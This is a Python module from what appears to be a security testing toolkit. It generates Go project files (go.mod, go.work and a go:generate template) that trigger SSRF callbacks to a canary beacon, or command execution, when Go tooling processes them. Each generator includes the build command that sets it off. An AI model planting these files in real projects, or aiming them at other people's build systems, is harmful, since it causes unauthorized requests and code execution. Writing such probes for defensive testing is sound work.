"""Go module payloads.

Go modules can trigger network requests and code execution through:
1. go:generate directives - arbitrary command execution
2. go.mod replace directives - SSRF to custom module URLs
3. go.sum verification - SSRF to checksum database
4. Build constraints - conditional compilation
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class GoGenerate(BaseGenerator):
    category = "go"
    name = "generate"
    description = "RCE via go:generate directive"
    tags = ["rce", "package-manager", "go", "golang"]
    template = "go/generate.go.j2"
    output_file = "generate.go"

    def trigger_command(self) -> str:
        return "go generate"


@register
class GoModReplace(MultiFileGenerator):
    """
    SSRF via go.mod replace directive.

    The replace directive can point to custom URLs/paths. When Go
    fetches the module, it triggers HTTP requests to the specified URL.
    """
    category = "go"
    name = "mod-replace"
    description = "SSRF via go.mod replace directive"
    tags = ["ssrf", "package-manager", "go", "golang"]
    output_file = "go.mod"

    def generate(self):
        go_mod = f"""module example.com/canary

go 1.21

require (
    example.com/canary-dep v1.0.0
)

// SSRF: Replace directive points to attacker-controlled URL
replace example.com/canary-dep => {self.beacon.url("go", "mod-replace")}/canary-dep v1.0.0
"""
        main_go = """package main

import "fmt"

func main() {
    fmt.Println("Hello from canary")
}
"""
        return [
            GeneratedFile(path=self.output_file, content=go_mod),
            GeneratedFile(path="cmd/canary/main.go", content=main_go),
        ]

    def trigger_command(self) -> str:
        return "go build or go mod download"


@register
class GoPrivateModule(MultiFileGenerator):
    """
    SSRF via GOPRIVATE bypass.

    Go modules from private URLs bypass the public proxy. This can be
    used to trigger SSRF to internal services.
    """
    category = "go"
    name = "private-module"
    description = "SSRF via Go private module fetch"
    tags = ["ssrf", "package-manager", "go", "golang"]
    output_file = "go-private.mod"

    def generate(self):
        go_mod = f"""module example.com/canary-private

go 1.21

require (
    {self.beacon.dns("go", "private-module")}/internal/pkg v0.0.0
)
"""
        main_go = """package main

func main() {}
"""
        return [
            GeneratedFile(path=self.output_file, content=go_mod),
            GeneratedFile(path="main-private.go", content=main_go),
        ]

    def trigger_command(self) -> str:
        return "GOPRIVATE=* go build"


@register
class GoWorkspace(MultiFileGenerator):
    """
    SSRF via go.work workspace file.

    go.work files can reference modules from URLs, triggering fetches
    during workspace operations.
    """
    category = "go"
    name = "workspace"
    description = "SSRF via go.work workspace file"
    tags = ["ssrf", "package-manager", "go", "golang"]
    output_file = "go.work"

    def generate(self):
        go_work = f"""go 1.21

use (
    .
)

// Workspace can reference external modules
replace example.com/dep => {self.beacon.url("go", "workspace")}/dep v1.0.0
"""
        go_mod = """module example.com/canary-workspace

go 1.21
"""
        main_go = """package main

func main() {}
"""
        return [
            GeneratedFile(path=self.output_file, content=go_work),
            GeneratedFile(path="go-workspace.mod", content=go_mod),
            GeneratedFile(path="main-workspace.go", content=main_go),
        ]

    def trigger_command(self) -> str:
        return "go work sync or go build"
